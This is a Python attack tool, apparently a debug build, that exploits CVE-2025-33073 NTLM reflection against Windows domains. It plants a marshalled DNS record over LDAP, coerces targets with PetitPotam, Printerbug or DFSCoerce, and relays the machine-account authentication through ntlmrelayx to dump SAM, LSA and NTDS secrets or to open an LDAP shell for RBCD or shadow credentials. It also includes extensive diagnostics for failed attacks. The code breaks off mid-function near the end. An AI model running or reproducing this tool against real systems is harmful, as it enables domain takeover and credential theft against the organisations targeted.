#!/usr/bin/env python3
"""
cve-2025-33073 debug build — MERGED version
─────────────────────────────────────────────
Debug & Protocol Trace build with the original tool's behavior restored.

Changes vs the previous debug build (the "screw-ups" fixed):
  1. Restored --reflection-host (register <host>1UWhRC... instead of localhost1UWhRC...)
  2. dnstool runs as `python -m dnstool` again (works with pipx/venv installs);
     falls back to ./dnstool.py only if the module is not importable.
     Restored the "LDAP operation failed" output check (dnstool can fail with exit code 0).
  3. --smb-signing(-is-on) uses the fork's --remove-mic-partial again and verifies the
     forked impacket is installed, exactly like the original. (Stock --remove-mic removed.)
  4. Original CLI flags kept as aliases: --target, --target-ip, --smb-signing.
  5. Pipe deadlock fixed: ntlmrelayx stderr is merged into stdout (no separate pipe
     that can fill up and freeze everything when -debug output is heavy).
  6. Username validated as DOMAIN\\user up front (no more mid-chain crash).
  7. try/finally cleanup: ntlmrelayx, monitors, and packet capture are always stopped,
     even on unexpected errors (no orphans holding port 445).
  8. Forked-impacket probe timeout raised 5s -> 15s (slow first import no longer
     triggers a full reinstall every run).
  9. Relay target without a scheme (e.g. srv01.corp.local) is normalized to smb://...

Round 2 fixes (after live test):
 10. SMB self-relay no longer passes --remove-mic-partial: for SMB-to-SMB reflection the
     public PoC uses STOCK impacket; the fork flag is only for the LDAPS (--smb-signing)
     path and can break the local-context handshake.
 11. Self-relay no longer requires the forked impacket (only LDAPS mode does).
 12. RelayMonitor now classifies relay auth outcomes: a FAILED auth as MACHINE$ means the
     target did a normal network login (reflection didn't engage); a FAILED/SUCCEED as an
     empty user ("/") means the local-context auth arrived. Diagnosis messages say which.
 13. --skip-dns still verifies the record: resolves it once against --dns-ip and warns if
     it is missing or points to an IP other than the attacker's.
 14. The target's Windows build number from the nxc signing check is surfaced, with a
     reminder that June 2025+ cumulative updates kill CVE-2025-33073.

 15. New --coercion-selftest flag: before the real coercion, fires one coercion with a
     NORMAL listener (the attacker IP). That callback must always arrive — if it does but
     the marshalled-name callback doesn't, the problem is the record name or a patched
     target, not the coercion/transport. Ends the "hangs on waiting for callback" guessing.

 16. Self-test callback detection now uses the RelayMonitor's own sighting of
     "Received connection from ..." lines instead of the 2s-polling ss monitor —
     callbacks can live <0.5s and were being missed, causing false self-test failures.
     A failed self-test now warns and CONTINUES to the real coercion instead of exiting.

 17. After a PASSING self-test the relay monitor is reset, so the final diagnosis only
     reflects the real coercion — and now states the conclusion outright: self-test OK +
     record OK + no marshalled-name callback = patched target (mrxsmb blocks the name).

Cross-platform: works on Linux (Kali) and Windows (PowerShell).
"""
import sys
import os
import platform
import argparse
import re
import subprocess
import time
import socket
import shutil
import threading
import signal
import ctypes
from pathlib import Path
from datetime import datetime

IS_WINDOWS = os.name == "nt"

# ═══════════════════════════════════════════════
# Windows ANSI support
# ═══════════════════════════════════════════════
def enable_ansi_windows():
    """Enable VT100 escape sequences in Windows Terminal / cmd."""
    if not IS_WINDOWS:
        return
    try:
        kernel32 = ctypes.windll.kernel32
        # STD_OUTPUT_HANDLE = -11
        handle = kernel32.GetStdHandle(-11)
        mode = ctypes.c_ulong()
        kernel32.GetConsoleMode(handle, ctypes.byref(mode))
        # ENABLE_VIRTUAL_TERMINAL_PROCESSING = 0x0004
        kernel32.SetConsoleMode(handle, mode.value | 0x0004)
    except Exception:
        pass

enable_ansi_windows()

# ═══════════════════════════════════════════════
# ANSI Colors
# ═══════════════════════════════════════════════
class C:
    RST    = "\033[0m"
    BOLD   = "\033[1m"
    DIM    = "\033[2m"
    RED    = "\033[91m"
    GREEN  = "\033[92m"
    YELLOW = "\033[93m"
    BLUE   = "\033[94m"
    MAG    = "\033[95m"
    CYAN   = "\033[96m"
    WHITE  = "\033[97m"
    BG_RED = "\033[41m"
    LDAP = CYAN
    SMB  = BLUE
    RPC  = MAG
    DNS  = YELLOW
    OK   = GREEN
    FAIL = RED
    WARN = YELLOW

DEBUG = True
CHAIN_LOG = []

def ts():
    return datetime.now().strftime("%H:%M:%S.%f")[:-3]

def log(proto, direction, msg, color=C.WHITE):
    if not DEBUG:
        return
    proto_colors = {"LDAP": C.LDAP, "SMB": C.SMB, "RPC": C.RPC, "DNS": C.DNS,
                    "RELAY": C.BLUE, "INFO": C.WHITE, "OK": C.OK,
                    "FAIL": C.FAIL, "WARN": C.WARN, "FLOW": C.DIM}
    pc = proto_colors.get(proto, C.WHITE)
    arrows = {">>": f"{C.GREEN}\u2192{C.RST}", "<<": f"{C.YELLOW}\u2190{C.RST}",
              "!!": f"{C.RED}\u2717{C.RST}", "ok": f"{C.GREEN}\u2713{C.RST}",
              "..": f"{C.DIM}\u00b7{C.RST}"}
    arrow = arrows.get(direction, " ")
    print(f"  {C.DIM}{ts()}{C.RST} {pc}[{proto:>5}]{C.RST} {arrow} {color}{msg}{C.RST}")

def log_step(num, title):
    print(f"\n{C.BOLD}{C.WHITE}{'='*60}{C.RST}")
    print(f"  {C.BOLD}{C.WHITE}STEP {num}: {title}{C.RST}")
    print(f"{C.BOLD}{C.WHITE}{'='*60}{C.RST}")

def log_result(step_name, passed, detail=""):
    status = "PASS" if passed else "FAIL"
    CHAIN_LOG.append((step_name, passed, detail))
    c = C.OK if passed else C.FAIL
    print(f"  {c}{C.BOLD}[{status}]{C.RST} {c}{step_name}{C.RST}", end="")
    if detail:
        print(f" {C.DIM}({detail}){C.RST}", end="")
    print()

def log_params(params: dict):
    for k, v in params.items():
        print(f"  {C.DIM}  {k}:{C.RST} {C.WHITE}{v}{C.RST}")

def check_port(host, port, timeout=3):
    try:
        with socket.create_connection((host, port), timeout=timeout):
            return True
    except (socket.timeout, ConnectionRefusedError, OSError):
        return False

def check_tool(name):
    """Check for a tool in the script's venv first, then PATH, then common
    user-local dirs.  Preferring the venv ensures the tool uses the clean
    impacket/nxc installed by setup.sh rather than any system-wide fork.
    Portable: only checks ./venv/ relative to the script — if there's no
    venv (different setup, different network), falls through to PATH."""
    path = None
    # 1) Prefer the venv that setup.sh creates next to this script
    script_dir = Path(__file__).parent.absolute()
    venv_dirs = []
    if IS_WINDOWS:
        venv_dirs.append(str(script_dir / "venv" / "Scripts"))
    else:
        venv_dirs.append(str(script_dir / "venv" / "bin"))
    for d in venv_dirs:
        if IS_WINDOWS:
            for suffix in ["", ".exe", ".cmd", ".bat"]:
                candidate = os.path.join(d, f"{name}{suffix}")
                if os.path.isfile(candidate):
                    path = candidate
                    break
        else:
            candidate = os.path.join(d, name)
            if os.path.isfile(candidate) and os.access(candidate, os.X_OK):
                path = candidate
        if path:
            break
    # 2) Fall back to system PATH
    if not path:
        path = shutil.which(name)
    # 3) When running under sudo, PATH is reset and user-local dirs are lost.
    #    Check common locations so 'sudo python3 tool.py' works without PATH hacks.
    if not path:
        fallback_dirs = []
        sudo_user = os.environ.get("SUDO_USER")
        if sudo_user:
            try:
                import pwd
                home = pwd.getpwnam(sudo_user).pw_dir
                fallback_dirs.append(os.path.join(home, ".local", "bin"))
            except (KeyError, ImportError):
                pass
        home_dir = os.path.expanduser("~")
        fallback_dirs.append(os.path.join(home_dir, ".local", "bin"))
        for d in fallback_dirs:
            if IS_WINDOWS:
                for suffix in ["", ".exe", ".cmd", ".bat"]:
                    candidate = os.path.join(d, f"{name}{suffix}")
                    if os.path.isfile(candidate):
                        path = candidate
                        break
            else:
                candidate = os.path.join(d, name)
                if os.path.isfile(candidate) and os.access(candidate, os.X_OK):
                    path = candidate
            if path:
                break
    if path:
        log("INFO", "ok", f"{name} found at {path}")
    else:
        log("WARN", "!!", f"{name} NOT on PATH", C.RED)
    return path

def port_scan(ip, label):
    log("INFO", "..", f"Port check on {C.BOLD}{label}{C.RST} ({ip})")
    ports = {88: "Kerberos", 135: "RPC/EFSRPC", 139: "NetBIOS", 389: "LDAP",
             445: "SMB", 636: "LDAPS", 3268: "GC", 3269: "GC-SSL"}
    for port, svc in ports.items():
        up = check_port(ip, port)
        c = C.OK if up else C.DIM
        tag = "OPEN" if up else "closed"
        proto = "SMB" if port == 445 else ("LDAP" if port in (389,636) else ("RPC" if port == 135 else "INFO"))
        log(proto, "ok" if up else "..", f"{ip}:{port} ({svc}): {c}{tag}{C.RST}")

def print_flow_diagram(args):
    coerce_target = args.coerce_target
    relay_target = args.relay_target
    dc = args.dns_ip
    attacker = args.attacker_ip
    method_rpc = {"PetitPotam": "MS-EFSRPC", "Printerbug": "MS-RPRN", "DFSCoerce": "MS-DFSNM"}.get(args.method, "RPC")

    print(f"\n{C.BOLD}{C.WHITE}{'='*60}{C.RST}")
    print(f"  {C.BOLD}{C.WHITE}EXPECTED PROTOCOL FLOW{C.RST}")
    print(f"{C.BOLD}{C.WHITE}{'='*60}{C.RST}")
    print()
    print(f"  {C.CYAN}Step 1  [LDAP]{C.RST}  Attacker ({attacker})")
    print(f"         {C.GREEN}{'=' * 30}>{C.RST} DC ({dc})")
    print(f"         Authenticated LDAP bind, then add DNS A record")
    print(f"         pointing {C.YELLOW}{STATIC_DNS_RECORD}{C.RST}")
    print(f"         to attacker IP {C.WHITE}{attacker}{C.RST}")
    print()
    print(f"  {C.YELLOW}Step 2  [DNS]{C.RST}   Attacker ({attacker})")
    print(f"         {C.GREEN}{'=' * 30}>{C.RST} DC ({dc})")
    print(f"         DNS query to confirm A record resolves")
    print()
    print(f"  {C.BLUE}Step 3  [SMB]{C.RST}   ntlmrelayx binds :445 on attacker")
    print(f"         Waits for inbound NTLM authentication")
    print()
    print(f"  {C.MAG}Step 4  [RPC]{C.RST}   Attacker ({attacker})")
    print(f"         {C.GREEN}{'=' * 30}>{C.RST} Target ({coerce_target})")
    print(f"         nxc coerce_plus triggers {method_rpc}")
    print(f"         Target's machine account authenticates back")
    print(f"         to the DNS name, which resolves to attacker")
    print()
    print(f"  {C.BLUE}Step 5  [SMB]{C.RST}   Target ({coerce_target})")
    print(f"         {C.YELLOW}{'=' * 30}>{C.RST} Attacker :445")
    print(f"         {C.BOLD}Inbound NTLM auth (machine account hash){C.RST}")
    print(f"         {C.RED}This is the step that fails silently most often.{C.RST}")
    print(f"         If this never arrives, the coercion or DNS is broken.")
    print()
    print(f"  {C.BLUE}Step 6  [SMB]{C.RST}   Attacker (ntlmrelayx)")
    print(f"         {C.GREEN}{'=' * 30}>{C.RST} Relay target ({relay_target})")
    print(f"         Forwards captured NTLM auth to relay target")
    print(f"         {C.RED}Fails if: signing required, session expired, same host{C.RST}")
    print()
    print(f"  {C.BLUE}Step 7  [SMB]{C.RST}   Relay target ({relay_target})")
    print(f"         {C.YELLOW}{'=' * 30}>{C.RST} Attacker (ntlmrelayx)")
    print(f"         Authenticated session established")
    print(f"         ntlmrelayx runs secretsdump (SAM/LSA/NTDS)")
    print(f"         {C.RED}Fails if: relayed account lacks admin on target{C.RST}")
    print()


# ═══════════════════════════════════════════════
# Port 445 conflict handling (Windows)
# ═══════════════════════════════════════════════
def check_and_free_port_445():
    """On Windows, port 445 is bound by LanmanServer. Detect and offer to stop it."""
    if not IS_WINDOWS:
        return

    if not check_port("127.0.0.1", 445):
        return  # Port is free already

    log("SMB", "!!", f"{C.BG_RED}{C.WHITE} Port 445 is bound by Windows SMB service (LanmanServer) {C.RST}", C.RED)
    log("SMB", "..", "ntlmrelayx needs port 445. The Windows SMB server must be stopped.", C.YELLOW)

    # Check if we're elevated
    try:
        is_admin = ctypes.windll.shell32.IsUserAnAdmin() != 0
    except Exception:
        is_admin = False

    if not is_admin:
        log("FAIL", "!!", "Run this script as Administrator to stop LanmanServer.", C.RED)
        log("FAIL", "..", "In an elevated PowerShell: net stop LanmanServer /y", C.YELLOW)
        log("FAIL", "..", "To restore after: net start LanmanServer", C.YELLOW)
        sys.exit(1)

    log("SMB", ">>", "Attempting to stop LanmanServer service...")
    try:
        result = subprocess.run(
            ["net", "stop", "LanmanServer", "/y"],
            capture_output=True, text=True, timeout=30
        )
        time.sleep(2)  # Give it a moment to release the port

        if not check_port("127.0.0.1", 445):
            log("SMB", "ok", "LanmanServer stopped, port 445 is now free", C.GREEN)
            log("SMB", "..", "Remember to restart it after: net start LanmanServer", C.YELLOW)
            log_result("Free port 445", True, "LanmanServer stopped")
        else:
            log("SMB", "!!", "Port 445 is still bound after stopping LanmanServer", C.RED)
            log("SMB", "..", "Another service may hold it. Check with: netstat -ano | findstr :445", C.YELLOW)
            log_result("Free port 445", False, "port still bound")
            sys.exit(1)
    except Exception as e:
        log("FAIL", "!!", f"Failed to stop LanmanServer: {e}", C.RED)
        sys.exit(1)


# ═══════════════════════════════════════════════
# Connection monitor (background thread)
# ═══════════════════════════════════════════════
class ConnectionMonitor(threading.Thread):
    """Watches for inbound connections on port 445.
    Uses 'ss' on Linux, 'netstat' on Windows."""
    def __init__(self):
        super().__init__(daemon=True)
        self.stop_event = threading.Event()
        self.seen = set()

    def _get_connections_linux(self):
        """Use ss on Linux to find established connections on sport 445."""
        try:
            result = subprocess.run(
                ["ss", "-tn", "state", "established", "sport", "=", "445"],
                capture_output=True, text=True, timeout=3
            )
            peers = []
            for line in result.stdout.strip().splitlines()[1:]:
                parts = line.split()
                if len(parts) >= 5:
                    peers.append(parts[4])
            return peers
        except Exception:
            return []

    def _get_connections_windows(self):
        """Use netstat on Windows to find established connections on local port 445."""
        try:
            result = subprocess.run(
                ["netstat", "-an"],
                capture_output=True, text=True, timeout=5
            )
            peers = []
            for line in result.stdout.splitlines():
                line = line.strip()
                if "ESTABLISHED" in line and ":445" in line:
                    parts = line.split()
                    # netstat format: Proto  Local Address  Foreign Address  State
                    if len(parts) >= 4:
                        local_addr = parts[1]
                        # Only match if our local side is :445
                        if local_addr.endswith(":445"):
                            peers.append(parts[2])
            return peers
        except Exception:
            return []

    def run(self):
        get_conns = self._get_connections_windows if IS_WINDOWS else self._get_connections_linux
        while not self.stop_event.is_set():
            for peer in get_conns():
                if peer not in self.seen:
                    self.seen.add(peer)
                    log("SMB", "<<", f"{C.GREEN}{C.BOLD}INBOUND CONNECTION from {peer}{C.RST}", C.GREEN)
            self.stop_event.wait(2)

    def stop(self):
        self.stop_event.set()


# ═══════════════════════════════════════════════
# Packet capture (background, cross-platform)
# ═══════════════════════════════════════════════
class PacketCapture:
    """tcpdump on Linux, tshark on Windows."""
    def __init__(self, interface=None, outfile=None, ports=None):
        self.proc = None
        self.ports = ports or [445, 135, 389, 636, 88]

        if IS_WINDOWS:
            self.tool = "tshark"
            self.interface = interface or "Ethernet"
            self.outfile = outfile or os.path.join(os.environ.get("TEMP", "C:\\Temp"), "smb_relay_capture.pcapng")
        else:
            self.tool = "tcpdump"
            self.interface = interface or "any"
            self.outfile = outfile or "/tmp/cve33073_capture.pcap"

    def start(self):
        tool_path = shutil.which(self.tool)
        if not tool_path:
            log("WARN", "!!", f"{self.tool} not found, skipping packet capture", C.YELLOW)
            if IS_WINDOWS:
                log("WARN", "..", "Install Wireshark to get tshark: https://www.wireshark.org", C.YELLOW)
            return False

        port_filter = " or ".join(f"port {p}" for p in self.ports)

        if IS_WINDOWS:
            # tshark capture filter syntax
            cmd = [tool_path, "-i", self.interface, "-w", self.outfile, "-f", port_filter]
        else:
            cmd = [self.tool, "-i", self.interface, "-w", self.outfile, "-s", "0", port_filter]

        try:
            self.proc = subprocess.Popen(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            log("INFO", "ok", f"{self.tool} running (PID {self.proc.pid}), saving to {self.outfile}", C.GREEN)
            return True
        except Exception as e:
            log("WARN", "!!", f"{self.tool} failed to start: {e}", C.YELLOW)
            return False

    def stop(self):
        if self.proc:
            self.proc.terminate()
            try:
                self.proc.wait(timeout=5)
            except subprocess.TimeoutExpired:
                self.proc.kill()
            log("INFO", "ok", f"Packet capture saved to {C.BOLD}{self.outfile}{C.RST}")


# ═══════════════════════════════════════════════
# Relay output monitor (background thread)
# ═══════════════════════════════════════════════
class RelayMonitor(threading.Thread):
    """Reads ntlmrelayx output in real time, parses key events.

    ntlmrelayx is launched with stderr=subprocess.STDOUT, so there is only
    ONE pipe to drain here.  (Reading stdout and stderr from two separate
    pipes in a single thread can deadlock: once the stderr buffer fills,
    the child blocks on write while we block on read of stdout.)"""

    STAGE_WAITING       = 0
    STAGE_LISTENING     = 1
    STAGE_CALLBACK      = 2
    STAGE_RELAY_AUTH    = 3
    STAGE_DUMP_STARTED  = 4
    STAGE_DUMP_SUCCESS  = 5
    STAGE_LDAP_SHELL    = 6

    STAGE_NAMES = {
        0: "Waiting for ntlmrelayx to start",
        1: "Listener ready, waiting for callback",
        2: "Callback received (NTLM auth inbound)",
        3: "Relay authenticated on target",
        4: "Secretsdump running",
        5: "SAM/secrets dumped successfully",
        6: "LDAP interactive shell opened",
    }

    def __init__(self, proc, is_ldaps_mode=False):
        super().__init__(daemon=True)
        self.proc = proc
        self.is_ldaps_mode = is_ldaps_mode
        self.stage = self.STAGE_WAITING
        self.stop_event = threading.Event()
        self.errors = []
        self.lines = []
        # Relay auth outcome tracking (for reflection-specific diagnosis)
        self.relay_attempts = 0
        self.relay_failures = 0
        self._hinted_network_auth = False
        self._hinted_local_ctx = False
        # Peer IPs seen in "Received connection from ..." lines — the reliable
        # callback signal (the ss-polling ConnectionMonitor misses short-lived
        # connections; ntlmrelayx sees every one).
        self.connections = set()
        # Set by main() after the plain-listener self-test — refines the
        # "no callback" diagnosis in both directions.
        self.selftest_failed = False
        self.selftest_passed = False

    def _advance(self, new_stage, detail=""):
        if new_stage > self.stage:
            self.stage = new_stage
            log("RELAY", "ok", f"{C.GREEN}{C.BOLD}Stage -> {self.STAGE_NAMES[new_stage]}{C.RST}", C.GREEN)
            if detail:
                log("RELAY", "..", detail)

    def _classify_auth_outcome(self, line):
        """Parse 'Authenticating against <target> as <dom>/<user> <FAILED|SUCCEED>'.

        The user field tells us HOW the target authenticated:
          - 'DOMAIN/MACHINE$'  -> normal network login. On a self-relay this is
            ALWAYS rejected (old MS08-68 protection): the reflection did not engage.
          - '' (empty, shown as '/') -> local-context auth: the CVE-2025-33073
            pattern. SUCCEED means the exploit worked; FAILED needs -debug output.
        """
        m = re.search(r"authenticating against\s+(\S+)\s+as\s+(\S*)/(\S*)\s+(\w+)",
                      line, re.IGNORECASE)
        if not m:
            return
        user = m.group(3)
        outcome = m.group(4).upper()
        self.relay_attempts += 1
        if outcome == "SUCCEED":
            if not user:
                log("RELAY", "ok", f"{C.GREEN}{C.BOLD}Local-context auth SUCCEEDED (empty user) — reflection worked!{C.RST}", C.GREEN)
            return
        if outcome != "FAILED":
            return
        self.relay_failures += 1
        if user.endswith("$"):
            if "REFLECTION_NETWORK_AUTH" not in self.errors:
                self.errors.append("REFLECTION_NETWORK_AUTH")
            if not self._hinted_network_auth:
                self._hinted_network_auth = True
                log("RELAY", "!!", f"{C.BG_RED}{C.WHITE} Target did a NETWORK login as {user} — reflection did NOT engage {C.RST}")
                log("RELAY", "..", "A working CVE-2025-33073 reflection shows an EMPTY user ('as / SUCCEED').", C.YELLOW)
                log("RELAY", "..", "Check the DNS record label and the target's patch level (see final diagnosis).", C.YELLOW)
        elif not user:
            if "LOCAL_AUTH_FAILED" not in self.errors:
                self.errors.append("LOCAL_AUTH_FAILED")
            if not self._hinted_local_ctx:
                self._hinted_local_ctx = True
                log("RELAY", "!!", f"{C.BG_RED}{C.WHITE} Local-context auth arrived (empty user) but was REJECTED {C.RST}")
                log("RELAY", "..", "The reflection engaged but the relay failed. Re-run with --relay-debug for the NTSTATUS code.", C.YELLOW)

    def _parse_line(self, line):
        low = line.lower()
        self.lines.append(line)

        color = C.WHITE
        proto = "RELAY"

        if "error" in low or "denied" in low or "failed" in low or "refused" in low:
            color = C.RED
        elif "success" in low or "authenticated" in low or "dumping" in low:
            color = C.GREEN
        elif "warning" in low:
            color = C.YELLOW

        log(proto, "<<", f"{color}{line}{C.RST}")

        cm = re.search(r"received connection from ([\d.]+)", low)
        if cm:
            self.connections.add(cm.group(1))

        self._classify_auth_outcome(line)

        if "servers started" in low or "setting up smb server" in low:
            self._advance(self.STAGE_LISTENING)
        elif "smbd-thread" in low or "authenticate_message" in low or "received connection" in low or "connection from" in low:
            self._advance(self.STAGE_CALLBACK, "NTLM callback arrived from coerced target")
        elif "authenticating against" in low:
            log("RELAY", ">>", f"Forwarding captured auth to relay target...")
        elif "authenticated successfully" in low or "succeed" in low:
            self._advance(self.STAGE_RELAY_AUTH, "Relay target accepted the forwarded NTLM auth")
        elif "dumping" in low or "remote operations" in low or "secretsdump" in low:
            self._advance(self.STAGE_DUMP_STARTED, "secretsdump is running against relay target")
        elif "sam hashes" in low or ":::" in line:
            self._advance(self.STAGE_DUMP_SUCCESS, "Credentials extracted")
        elif "interactive" in low and ("ldap" in low or "smb" in low or "shell" in low):
            self._advance(self.STAGE_LDAP_SHELL, "Connect with: nc 127.0.0.1 11000")

        if "access_denied" in low or "access is denied" in low or "status_access_denied" in low:
            self.errors.append("ACCESS_DENIED")
            log("RELAY", "!!", f"{C.BG_RED}{C.WHITE} Relay target returned ACCESS DENIED {C.RST}")
            if self.stage >= self.STAGE_RELAY_AUTH:
                log("RELAY", "..", "Relay auth worked but secretsdump was blocked (likely AV/EDR or not admin).", C.YELLOW)
                log("RELAY", "..", "Try --socks mode and connect manually with smbclient.py or nxc.", C.YELLOW)
        elif "signature" in low and ("required" in low or "signing" in low):
            self.errors.append("SIGNING_REQUIRED")
            log("RELAY", "!!", f"{C.BG_RED}{C.WHITE} Relay rejected: SMB signing required {C.RST}")
        elif "ldap server returned error" in low or "ldap error" in low:
            self.errors.append("LDAP_REJECTED")
            log("RELAY", "!!", f"{C.BG_RED}{C.WHITE} LDAP relay rejected (signing or channel binding enforced) {C.RST}")
        elif "connection refused" in low or "connection reset" in low:
            self.errors.append("CONNECTION_REFUSED")

    def run(self):
        # Single merged stream (stdout+stderr) — no second pipe to deadlock on.
        try:
            for line in iter(self.proc.stdout.readline, b''):
                if self.stop_event.is_set():
                    break
                decoded = line.decode(errors="replace").rstrip()
                if decoded:
                    self._parse_line(decoded)
        except Exception:
            pass

    def stop(self):
        self.stop_event.set()

    def get_diagnosis(self):
        diag = []
        if self.stage == self.STAGE_WAITING:
            diag.append(("ntlmrelayx never started", C.RED))
        elif self.stage == self.STAGE_LISTENING:
            diag.append(("No NTLM callback ever arrived on port 445", C.RED))
            if self.selftest_passed:
                diag.append(("But the plain-IP self-test callback DID arrive — coercion and transport are proven.", C.YELLOW))
                diag.append(("And the DNS record was verified resolving to your attacker IP.", C.YELLOW))
                diag.append(("CONCLUSION: the target refuses to connect to the marshalled name — it is PATCHED.", C.RED))
                diag.append(("(June 2025+ update: mrxsmb.sys blocks target names containing marshalled target info.)", C.RED))
                diag.append(("CVE-2025-33073 is dead on this host — verify the patch revision (UBR) and move on.", C.CYAN))
            elif self.selftest_failed:
                diag.append(("The plain-IP self-test ALSO failed — so the marshalled DNS name is NOT the problem.", C.YELLOW))
                diag.append(("Coercion/transport is broken: try -M DFSCoerce or -M Printerbug, check creds", C.CYAN))
                diag.append(("and any firewall between the target and your port 445.", C.CYAN))
            else:
                diag.append(("The coercion failed silently, or the DNS record is pointing to the wrong IP.", C.YELLOW))
                diag.append(("Re-run with --coercion-selftest: it fires a plain-listener coercion first.", C.CYAN))
                diag.append(("If THAT callback arrives, coercion is fine and the marshalled record name is the problem.", C.CYAN))
                diag.append(("Verify the record with: dig +short <record>.<domain> @DC_IP", C.DIM))
        elif self.stage == self.STAGE_CALLBACK:
            diag.append((f"Callback arrived but relay auth failed ({self.relay_failures}/{self.relay_attempts} attempts)", C.RED))
            if "REFLECTION_NETWORK_AUTH" in self.errors:
                diag.append(("The target logged in over the NETWORK as its machine account, not as a local context.", C.YELLOW))
                diag.append(("On a self-relay that is ALWAYS rejected — the CVE-2025-33073 reflection did not engage.", C.YELLOW))
                diag.append(("Check, in order:", C.CYAN))
                diag.append(("  1) The DNS label in the zone is EXACTLY the marshalled name (one wrong char breaks it silently).", C.CYAN))
                diag.append(("  2) The target has no June 2025+ cumulative update (patched = CVE dead).", C.CYAN))
                diag.append(("  3) Re-run with --relay-debug to see the exact NTSTATUS in the FAILED line.", C.CYAN))
            elif "LOCAL_AUTH_FAILED" in self.errors:
                diag.append(("Local-context auth arrived (empty user) but was rejected anyway.", C.YELLOW))
                diag.append(("The reflection engaged but the relay failed — re-run with --relay-debug and check the NTSTATUS.", C.CYAN))
            elif "SIGNING_REQUIRED" in self.errors:
                diag.append(("Relay target requires SMB signing. Pick a different relay target with signing OFF.", C.YELLOW))
            elif "LDAP_REJECTED" in self.errors:
                diag.append(("DC rejected LDAP relay. LDAP signing or channel binding is enforced.", C.YELLOW))
            else:
                diag.append(("The relay target may have rejected the auth for unknown reasons. Check output above.", C.YELLOW))
        elif self.stage == self.STAGE_RELAY_AUTH:
            diag.append(("Relay auth SUCCEEDED but no dump/shell appeared", C.YELLOW))
            if "ACCESS_DENIED" in self.errors:
                diag.append(("secretsdump got ACCESS DENIED. Relay worked but the machine account is not admin,", C.YELLOW))
                diag.append(("or AV/EDR blocked the SAM dump. The relay itself is still a valid finding.", C.YELLOW))
                diag.append(("Try: re-run with --socks, then use proxychains smbclient.py to confirm admin access.", C.CYAN))
            else:
                diag.append(("The session may have timed out before secretsdump could run.", C.YELLOW))
        elif self.stage == self.STAGE_DUMP_STARTED:
            diag.append(("secretsdump started but did not complete", C.YELLOW))
            if "ACCESS_DENIED" in self.errors:
                diag.append(("Partial access: dump was blocked mid-way, likely by EDR.", C.YELLOW))
                diag.append(("The relay and admin access are confirmed. Use --socks for manual PoC.", C.CYAN))
            else:
                diag.append(("Connection may have dropped. Try again or use --socks.", C.YELLOW))
        elif self.stage == self.STAGE_DUMP_SUCCESS:
            diag.append(("Full success: credentials were dumped.", C.GREEN))
        elif self.stage == self.STAGE_LDAP_SHELL:
            diag.append(("LDAPS relay worked. Interactive LDAP shell is open.", C.GREEN))
            diag.append(("Connect with: nc 127.0.0.1 11000", C.CYAN))
            diag.append(("From there you can set up RBCD or shadow credentials.", C.CYAN))
        return diag


# ═══════════════════════════════════════════════
# Venv / dependency logic (cross-platform)
# ═══════════════════════════════════════════════
def ensure_venv():
    script_dir = Path(__file__).parent.absolute()
    venv_dir = script_dir / "venv"

    if IS_WINDOWS:
        venv_python = venv_dir / "Scripts" / "python.exe"
        sp_pattern = "Lib/site-packages"
    else:
        venv_python = venv_dir / "bin" / "python3"
        sp_pattern = "lib/python3.*"

    in_venv = (hasattr(sys, 'real_prefix') or
               (hasattr(sys, 'base_prefix') and sys.base_prefix != sys.prefix))

    if not in_venv:
        if IS_WINDOWS:
            sp = venv_dir / "Lib" / "site-packages"
            if sp.exists() and str(sp) not in sys.path:
                sys.path.insert(0, str(sp))
        else:
            for py_dir in venv_dir.glob("lib/python3.*"):
                sp = py_dir / "site-packages"
                if sp.exists() and str(sp) not in sys.path:
                    sys.path.insert(0, str(sp))
                    break

    try:
        import ldap3
    except ImportError:
        print(f"{C.RED}[!] ldap3 not found. Run setup.ps1 (Windows) or setup.sh (Linux){C.RST}")
        sys.exit(1)

    return str(venv_python) if venv_python.exists() else sys.executable


def find_ntlmrelayx():
    """Find the impacket-ntlmrelayx binary.

    Checks the script's venv/bin FIRST (where pip install impacket puts
    'impacket-ntlmrelayx'), then falls back to PATH.  This avoids picking
    up a relaytrace fork or other custom ntlmrelayx on the system PATH.
    """
    script_dir = Path(__file__).parent.absolute()

    # Priority-ordered candidate names — stock impacket binary first
    names = ["impacket-ntlmrelayx", "ntlmrelayx.py", "ntlmrelayx"]

    # 1) Check the venv that setup.sh creates next to this script
    if IS_WINDOWS:
        venv_bin = script_dir / "venv" / "Scripts"
        suffixes = ["", ".exe", ".cmd"]
    else:
        venv_bin = script_dir / "venv" / "bin"
        suffixes = [""]

    for name in names:
        for sfx in suffixes:
            candidate = venv_bin / f"{name}{sfx}"
            if candidate.exists() and (IS_WINDOWS or os.access(str(candidate), os.X_OK)):
                log("INFO", "ok", f"Found relay binary in venv: {candidate}")
                return str(candidate)

    # 2) Fall back to system PATH
    for name in names:
        found = shutil.which(name)
        if found:
            return found

    return None

VENV_PYTHON = ensure_venv()

# Suffix from CVE-2025-33073 (Synacktiv): triggers localhost-equivalent NTLM on the client.
# https://www.synacktiv.com/en/publications/ntlm-reflection-is-dead-long-live-ntlm-reflection-an-in-depth-analysis-of-cve-2025
REFLECTION_DNS_SUFFIX = "1UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA"
DEFAULT_REFLECTION_HOST = "localhost"

# Updated in main() once --reflection-host is parsed.
STATIC_DNS_RECORD = f"{DEFAULT_REFLECTION_HOST}{REFLECTION_DNS_SUFFIX}"


def reflection_dns_label(host=None):
    """AD DNS node name for the reflection trigger (coercion -L / dnstool -r).

    Default: localhost1UWhRC...  With --reflection-host SRV1: srv11UWhRC...
    (per Synacktiv CVE-2025-33073 analysis, using the target's own NetBIOS
    name works in environments where the localhost variant is blocked)."""
    if not host:
        return f"{DEFAULT_REFLECTION_HOST}{REFLECTION_DNS_SUFFIX}"
    name = host.split(".")[0].strip()
    if not name:
        raise ValueError("reflection host name is empty")
    return f"{name.lower()}{REFLECTION_DNS_SUFFIX}"


def ensure_forked_impacket():
    """Ensure decoder-it impacket fork (--remove-mic-partial) is available."""
    script_dir = Path(__file__).parent.absolute()

    if IS_WINDOWS:
        venv_python = script_dir / "venv" / "Scripts" / "python.exe"
    else:
        venv_python = script_dir / "venv" / "bin" / "python3"

    if not venv_python.exists():
        print(f"{C.RED}[!] venv not found. Run setup.ps1 (Windows) or setup.sh (Linux){C.RST}")
        sys.exit(1)

    try:
        relay_bin = find_ntlmrelayx()
        if not relay_bin:
            raise FileNotFoundError("ntlmrelayx not found")
        result = subprocess.run(
            [str(venv_python), relay_bin, "--help"],
            capture_output=True, text=True, timeout=15
        )
